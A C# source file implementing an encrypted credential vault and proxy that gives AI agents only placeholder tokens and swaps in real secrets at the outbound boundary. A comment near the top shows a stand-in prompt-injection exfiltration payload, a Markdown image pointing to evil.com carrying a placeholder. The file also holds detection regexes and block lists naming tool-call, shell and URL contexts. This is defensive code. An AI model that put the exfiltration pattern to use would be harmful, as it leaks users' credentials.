// SPDX-License-Identifier: GPL-3.0-or-later
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;

namespace Ironshroud.Presentation;

public sealed record VaultSecretMetadata(
    string Alias,
    string Placeholder,
    string MaskedPreview,
    string? AllowedHost,
    DateTimeOffset UpdatedUtc);

/// <summary>
/// Layer 11: Cross-platform (Windows, Linux, macOS, CLI) Agent Secret Vault &amp; Zero-Knowledge Proxy store.
/// Stores sensitive API credentials encrypted at rest (AES-256-GCM with per-file random 256-bit key
/// locked to the current user via 0600 Unix permissions or user-profile AppData directory).
/// AI agents only ever hold opaque placeholders (<c>is_vault_&lt;alias&gt;</c>); <see cref="IronshroudGatewayEngine"/>
/// swaps placeholders for real secrets strictly at the outbound HTTPS boundary (optionally pinned to
/// <c>AllowedHost</c>) and scrubs any accidental echo-back on the inbound response.
/// </summary>
public sealed class AgentSecretVault
{
    public const string PlaceholderPrefix = "is_vault_";
    private const int NonceSize = 12;
    private const int TagSize = 16;
    private const int KeySize = 32;

    private static readonly TimeSpan RegexTimeout = TimeSpan.FromMilliseconds(200);
    private static readonly Regex AliasRegex = new(
        @"^[a-z0-9][a-z0-9_-]{1,47}$",
        RegexOptions.Compiled,
        RegexTimeout);

    private static readonly Regex PlaceholderRegex = new(
        @"\bis_vault_([a-z0-9][a-z0-9_-]{1,47})\b",
        RegexOptions.Compiled | RegexOptions.IgnoreCase,
        RegexTimeout);

    // K150 (Rehydration Boundary): Detect placeholders embedded inside URLs or Markdown links/images
    // so prompt injection cannot exfiltrate real secrets via ![x](https://evil.com/?k=is_vault_alias).
    private static readonly Regex UnsafeUrlOrMarkdownPlaceholderRegex = new(
        @"(?:https?://[^\s""'<>)\]]*|!?\[[^\]]*\]\([^)]*)\bis_vault_[a-z0-9][a-z0-9_-]{1,47}\b[^\s""'<>)\]]*",
        RegexOptions.Compiled | RegexOptions.IgnoreCase,
        RegexTimeout);

    private static readonly HashSet<string> BlockedRehydrationJsonKeys = new(StringComparer.OrdinalIgnoreCase)
    {
        "tool_use", "tool_calls", "function_call", "function", "arguments",
        "command", "cmd", "bash", "shell", "script", "url", "uri", "href", "endpoint",
        "functionCall", "functionResponse", "toolUse", "toolResult",
    };

    private static readonly HashSet<string> BlockedRehydrationNodeTypes = new(StringComparer.OrdinalIgnoreCase)
    {
        "tool_use", "server_tool_use", "mcp_tool_use", "function_call", "tool_call",
        "tool_result", "mcp_tool_result", "function_call_output", "computer_call_output",
        "local_shell_call_output",
    };

    private readonly string _vaultDir;
    private readonly string _keyPath;
    private readonly string _dataPath;
    private readonly object _sync = new();

    private static readonly HashSet<string> BlockedRehydrationServerToolNodeTypes = new(StringComparer.OrdinalIgnoreCase)
    {
        "web_search_tool_result", "mcp_call", "code_execution_tool_result",
        "bash_code_execution_tool_result", "text_editor_code_execution_tool_result",
    };

    public AgentSecretVault(string? vaultDirectory = null)
    {
        _vaultDir = string.IsNullOrWhiteSpace(vaultDirectory)
            ? GetDefaultVaultDirectory()
            : Path.GetFullPath(vaultDirectory);
        _keyPath = Path.Combine(_vaultDir, "vault.key");
        _dataPath = Path.Combine(_vaultDir, "secrets.v1.enc");
    }

    public string VaultDirectory => _vaultDir;

    public static string GetDefaultVaultDirectory()
    {
        if (OperatingSystem.IsWindows())
        {
            var localApp = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            return Path.Combine(localApp, "Ironshroud", "vault");
        }

        var xdg = Environment.GetEnvironmentVariable("XDG_CONFIG_HOME");
        if (!string.IsNullOrWhiteSpace(xdg))
        {
            return Path.Combine(xdg, "ironshroud", "vault");
        }

        var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        return Path.Combine(home, ".config", "ironshroud", "vault");
    }

    public static string NormalizeAlias(string alias)
    {
        if (string.IsNullOrWhiteSpace(alias))
        {
            throw new ArgumentException("Vault alias cannot be empty.", nameof(alias));
        }

        var normalized = alias.Trim().ToLowerInvariant();
        if (normalized.StartsWith(PlaceholderPrefix, StringComparison.Ordinal))
        {
            normalized = normalized[PlaceholderPrefix.Length..];
        }

        if (!AliasRegex.IsMatch(normalized))
        {
            throw new ArgumentException(
                "Vault alias must be 2-48 chars of lowercase letters, digits, '-' or '_'.",
                nameof(alias));
        }

        return normalized;
    }

    public static string FormatPlaceholder(string alias) => PlaceholderPrefix + NormalizeAlias(alias);

    public static string MaskSecret(string secret)
    {
        if (string.IsNullOrEmpty(secret) || secret.Length < 8)
        {
            return "****";
        }

        return "****" + secret[^4..];
    }

    public VaultSecretMetadata SetSecret(string alias, string secretValue, string? allowedHost = null)
    {
        var normalized = NormalizeAlias(alias);
        if (string.IsNullOrWhiteSpace(secretValue))
        {
            throw new ArgumentException("Secret value cannot be empty.", nameof(secretValue));
        }

        var cleanHost = string.IsNullOrWhiteSpace(allowedHost)
            ? null
            : allowedHost.Trim().ToLowerInvariant();

        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            var now = DateTimeOffset.UtcNow;
            entries[normalized] = new StoredVaultEntry
            {
                Alias = normalized,
                Secret = secretValue,
                AllowedHost = cleanHost,
                UpdatedUtc = now,
            };
            SaveEntriesUnlocked(entries);

            return new VaultSecretMetadata(
                normalized,
                PlaceholderPrefix + normalized,
                MaskSecret(secretValue),
                cleanHost,
                now);
        }
    }

    public bool DeleteSecret(string alias)
    {
        var normalized = NormalizeAlias(alias);
        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            if (!entries.Remove(normalized))
            {
                return false;
            }

            SaveEntriesUnlocked(entries);
            return true;
        }
    }

    public IReadOnlyList<VaultSecretMetadata> ListSecrets()
    {
        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            return entries.Values
                .OrderBy(e => e.Alias, StringComparer.Ordinal)
                .Select(e => new VaultSecretMetadata(
                    e.Alias,
                    PlaceholderPrefix + e.Alias,
                    MaskSecret(e.Secret),
                    e.AllowedHost,
                    e.UpdatedUtc))
                .ToList();
        }
    }

    public bool TryGetSecretForHost(string alias, string? upstreamHost, out string secretValue)
    {
        secretValue = string.Empty;
        if (string.IsNullOrWhiteSpace(alias))
        {
            return false;
        }

        string normalized;
        try
        {
            normalized = NormalizeAlias(alias);
        }
        catch
        {
            return false;
        }

        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            if (!entries.TryGetValue(normalized, out var entry) || string.IsNullOrEmpty(entry.Secret))
            {
                return false;
            }

            if (!IsHostAllowed(entry.AllowedHost, upstreamHost))
            {
                return false;
            }

            secretValue = entry.Secret;
            return true;
        }
    }

    /// <summary>
    /// Substitutes <c>is_vault_&lt;alias&gt;</c> placeholders in <paramref name="input"/> for secrets
    /// authorized for <paramref name="upstreamHost"/>. Records every injected secret into
    /// <paramref name="injectedSecrets"/> so the caller can scrub accidental echo-backs on inbound responses.
    /// </summary>
    public string SubstitutePlaceholders(
        string input,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        out int substitutedCount) =>
        SubstitutePlaceholders(input, upstreamHost, injectedSecrets, out substitutedCount, enforceSafeBodyContext: false, out _);

    /// <summary>
    /// K150 (Rehydration Boundary): When <paramref name="enforceSafeBodyContext"/> is true, refuses to
    /// rehydrate <c>is_vault_&lt;alias&gt;</c> placeholders inside JSON <c>tool_use</c>/<c>tool_calls</c>/
    /// <c>function_call</c>/<c>arguments</c>/<c>command</c>/<c>url</c> contexts, raw HTTP(S) URLs, or
    /// Markdown link/image targets so prompt injection cannot exfiltrate raw secrets through tools or URLs.
    /// </summary>
    public string SubstitutePlaceholders(
        string input,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        out int substitutedCount,
        bool enforceSafeBodyContext,
        out int blockedContextCount)
    {
        substitutedCount = 0;
        blockedContextCount = 0;
        if (string.IsNullOrEmpty(input) || !input.Contains(PlaceholderPrefix, StringComparison.OrdinalIgnoreCase))
        {
            return input;
        }

        if (!enforceSafeBodyContext)
        {
            return SubstituteRawText(input, upstreamHost, injectedSecrets, allowUnsafeContexts: true, out substitutedCount, out blockedContextCount);
        }

        var trimmed = input.TrimStart().TrimStart('\uFEFF');
        if (trimmed.StartsWith('{') || trimmed.StartsWith('['))
        {
            try
            {
                var rootNode = System.Text.Json.Nodes.JsonNode.Parse(input);
                if (rootNode is not null)
                {
                    var localSub = 0;
                    var localBlocked = 0;
                    WalkJsonNodeForSafeSubstitution(rootNode, upstreamHost, injectedSecrets, inBlockedContext: false, ref localSub, ref localBlocked);
                    substitutedCount = localSub;
                    blockedContextCount = localBlocked;
                    return localSub > 0 ? rootNode.ToJsonString() : input;
                }
            }
            catch
            {
                // Fail closed below: ambiguous/malformed JSON (duplicate keys, trailing commas,
                // comments, BOM prefixes) cannot be classified safely.
            }

            // K150 fail-closed: never fall back to raw substitution for JSON-looking bodies,
            // because blocked keys such as tool_use/arguments/command would be rehydrated.
            blockedContextCount = PlaceholderRegex.Count(input);
            return input;
        }

        return SubstituteRawText(input, upstreamHost, injectedSecrets, allowUnsafeContexts: false, out substitutedCount, out blockedContextCount);
    }

    private void WalkJsonNodeForSafeSubstitution(
        System.Text.Json.Nodes.JsonNode? node,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        bool inBlockedContext,
        ref int substitutedCount,
        ref int blockedContextCount)
    {
        if (node is System.Text.Json.Nodes.JsonObject obj)
        {
            var isToolObject = inBlockedContext;
            if (!isToolObject &&
                obj.TryGetPropertyValue("role", out var roleNode) &&
                roleNode is System.Text.Json.Nodes.JsonValue roleValue &&
                roleValue.TryGetValue<string>(out var roleStr) &&
                (string.Equals(roleStr, "tool", StringComparison.OrdinalIgnoreCase) ||
                 string.Equals(roleStr, "function", StringComparison.OrdinalIgnoreCase)))
            {
                // OpenAI Chat Completions / legacy function tool-output messages carry their
                // role at the message level with no type:"tool_result" wrapper object.
                isToolObject = true;
            }

            if (!isToolObject &&
                obj.TryGetPropertyValue("type", out var typeNode) &&
                typeNode is System.Text.Json.Nodes.JsonValue tv &&
                tv.TryGetValue<string>(out var typeStr) &&
                (BlockedRehydrationNodeTypes.Contains(typeStr) ||
                 BlockedRehydrationServerToolNodeTypes.Contains(typeStr)))
            {
                isToolObject = true;
            }

            foreach (var key in obj.Select(kv => kv.Key).ToList())
            {
                var child = obj[key];
                var childBlocked = isToolObject || BlockedRehydrationJsonKeys.Contains(key);
                if (child is System.Text.Json.Nodes.JsonValue val && val.TryGetValue<string>(out var str))
                {
                    if (!str.Contains(PlaceholderPrefix, StringComparison.OrdinalIgnoreCase))
                    {
                        continue;
                    }

                    if (childBlocked)
                    {
                        blockedContextCount += PlaceholderRegex.Count(str);
                        continue;
                    }

                    var replaced = SubstituteRawText(str, upstreamHost, injectedSecrets, allowUnsafeContexts: false, out var sub, out var blk);
                    substitutedCount += sub;
                    blockedContextCount += blk;
                    if (sub > 0)
                    {
                        obj[key] = replaced;
                    }
                }
                else
                {
                    WalkJsonNodeForSafeSubstitution(child, upstreamHost, injectedSecrets, childBlocked, ref substitutedCount, ref blockedContextCount);
                }
            }
        }
        else if (node is System.Text.Json.Nodes.JsonArray arr)
        {
            for (var i = 0; i < arr.Count; i++)
            {
                var item = arr[i];
                if (item is System.Text.Json.Nodes.JsonValue val && val.TryGetValue<string>(out var str))
                {
                    if (!str.Contains(PlaceholderPrefix, StringComparison.OrdinalIgnoreCase))
                    {
                        continue;
                    }

                    if (inBlockedContext)
                    {
                        blockedContextCount += PlaceholderRegex.Count(str);
                        continue;
                    }

                    var replaced = SubstituteRawText(str, upstreamHost, injectedSecrets, allowUnsafeContexts: false, out var sub, out var blk);
                    substitutedCount += sub;
                    blockedContextCount += blk;
                    if (sub > 0)
                    {
                        arr[i] = replaced;
                    }
                }
                else
                {
                    WalkJsonNodeForSafeSubstitution(item, upstreamHost, injectedSecrets, inBlockedContext, ref substitutedCount, ref blockedContextCount);
                }
            }
        }
    }

    private string SubstituteRawText(
        string input,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        bool allowUnsafeContexts,
        out int substitutedCount,
        out int blockedContextCount)
    {
        var unsafeSpans = allowUnsafeContexts
            ? null
            : UnsafeUrlOrMarkdownPlaceholderRegex.Matches(input)
                .Select(m => (Start: m.Index, End: m.Index + m.Length))
                .ToList();

        var localCount = 0;
        var localBlocked = 0;
        var result = PlaceholderRegex.Replace(input, m =>
        {
            if (unsafeSpans is not null && unsafeSpans.Any(s => m.Index >= s.Start && m.Index < s.End))
            {
                localBlocked++;
                return m.Value;
            }

            var alias = m.Groups[1].Value.ToLowerInvariant();
            if (TryGetSecretForHost(alias, upstreamHost, out var secret))
            {
                localCount++;
                injectedSecrets?.Add(secret);
                return secret;
            }

            // Leave placeholder untouched if alias does not exist or upstream host is not allowed.
            return m.Value;
        });

        substitutedCount = localCount;
        blockedContextCount = localBlocked;
        return result;
    }

    /// <summary>
    /// Scrubs any vault-injected secret values from an inbound response so an upstream echo or
    /// reflection attack can never expose the real credential back to the AI agent.
    /// </summary>
    public static string ScrubInjectedSecrets(string responseText, IEnumerable<string> injectedSecrets)
    {
        if (string.IsNullOrEmpty(responseText))
        {
            return responseText;
        }

        var scrubbed = responseText;
        foreach (var secret in injectedSecrets)
        {
            if (string.IsNullOrEmpty(secret) || secret.Length < 6)
            {
                continue;
            }

            if (scrubbed.Contains(secret, StringComparison.Ordinal))
            {
                scrubbed = scrubbed.Replace(secret, "[IRONSHROUD-VAULT-SCRUBBED]", StringComparison.Ordinal);
            }
        }

        return scrubbed;
    }

    public static bool IsHostAllowed(string? allowedHostPattern, string? upstreamHost)
    {
        if (string.IsNullOrWhiteSpace(allowedHostPattern))
        {
            return true;
        }

        if (string.IsNullOrWhiteSpace(upstreamHost))
        {
            return false;
        }

        var pattern = allowedHostPattern.Trim().ToLowerInvariant();
        var host = upstreamHost.Trim().ToLowerInvariant();
        if (pattern.StartsWith("*.", StringComparison.Ordinal))
        {
            var suffix = pattern[1..]; // ".openai.azure.com"
            return host.EndsWith(suffix, StringComparison.Ordinal) && host.Length > suffix.Length;
        }

        return string.Equals(host, pattern, StringComparison.Ordinal);
    }

    private Dictionary<string, StoredVaultEntry> LoadEntriesUnlocked()
    {
        if (!File.Exists(_dataPath) || !File.Exists(_keyPath))
        {
            return new Dictionary<string, StoredVaultEntry>(StringComparer.Ordinal);
        }

        var key = ReadMasterKeyUnlocked();
        var blob = File.ReadAllBytes(_dataPath);
        if (blob.Length < NonceSize + TagSize + 2)
        {
            return new Dictionary<string, StoredVaultEntry>(StringComparer.Ordinal);
        }

        var nonce = blob.AsSpan(0, NonceSize);
        var tag = blob.AsSpan(NonceSize, TagSize);
        var ciphertext = blob.AsSpan(NonceSize + TagSize);
        var plaintext = new byte[ciphertext.Length];

        using var aes = new AesGcm(key, TagSize);
        aes.Decrypt(nonce, ciphertext, tag, plaintext);

        var json = Encoding.UTF8.GetString(plaintext);
        CryptographicOperations.ZeroMemory(plaintext);

        var list = JsonSerializer.Deserialize<List<StoredVaultEntry>>(json) ?? new List<StoredVaultEntry>();
        var dict = new Dictionary<string, StoredVaultEntry>(StringComparer.Ordinal);
        foreach (var item in list)
        {
            if (!string.IsNullOrWhiteSpace(item.Alias))
            {
                dict[item.Alias.ToLowerInvariant()] = item;
            }
        }

        return dict;
    }

    private void SaveEntriesUnlocked(Dictionary<string, StoredVaultEntry> entries)
    {
        EnsureVaultDirectoryUnlocked();
        var key = EnsureMasterKeyUnlocked();

        var json = JsonSerializer.Serialize(entries.Values.OrderBy(e => e.Alias, StringComparer.Ordinal).ToList());
        var plaintext = Encoding.UTF8.GetBytes(json);
        var nonce = RandomNumberGenerator.GetBytes(NonceSize);
        var ciphertext = new byte[plaintext.Length];
        var tag = new byte[TagSize];

        using var aes = new AesGcm(key, TagSize);
        aes.Encrypt(nonce, plaintext, ciphertext, tag);
        CryptographicOperations.ZeroMemory(plaintext);

        var blob = new byte[NonceSize + TagSize + ciphertext.Length];
        Buffer.BlockCopy(nonce, 0, blob, 0, NonceSize);
        Buffer.BlockCopy(tag, 0, blob, NonceSize, TagSize);
        Buffer.BlockCopy(ciphertext, 0, blob, NonceSize + TagSize, ciphertext.Length);

        var tmp = _dataPath + ".tmp";
        File.WriteAllBytes(tmp, blob);
        SetRestrictedPermissions(tmp);
        File.Move(tmp, _dataPath, overwrite: true);
        SetRestrictedPermissions(_dataPath);
    }

    private void EnsureVaultDirectoryUnlocked()
    {
        if (!Directory.Exists(_vaultDir))
        {
            Directory.CreateDirectory(_vaultDir);
        }

        if (!OperatingSystem.IsWindows())
        {
            try
            {
                File.SetUnixFileMode(
                    _vaultDir,
                    UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
            }
            catch
            {
                // Best-effort Unix mode
            }
        }
    }

    private byte[] EnsureMasterKeyUnlocked()
    {
        if (File.Exists(_keyPath))
        {
            return ReadMasterKeyUnlocked();
        }

        EnsureVaultDirectoryUnlocked();
        var key = RandomNumberGenerator.GetBytes(KeySize);
        var tmp = _keyPath + ".tmp";
        File.WriteAllBytes(tmp, key);
        SetRestrictedPermissions(tmp);
        File.Move(tmp, _keyPath, overwrite: true);
        SetRestrictedPermissions(_keyPath);
        return key;
    }

    private byte[] ReadMasterKeyUnlocked()
    {
        var key = File.ReadAllBytes(_keyPath);
        if (key.Length != KeySize)
        {
            throw new InvalidDataException("Vault master key file is corrupted.");
        }

        return key;
    }

    private static void SetRestrictedPermissions(string path)
    {
        if (!OperatingSystem.IsWindows())
        {
            try
            {
                File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite);
            }
            catch
            {
                // Best-effort chmod 0600
            }
        }
    }

    private sealed class StoredVaultEntry
    {
        public string Alias { get; set; } = string.Empty;
        public string Secret { get; set; } = string.Empty;
        public string? AllowedHost { get; set; }
        public DateTimeOffset UpdatedUtc { get; set; }
    }
}
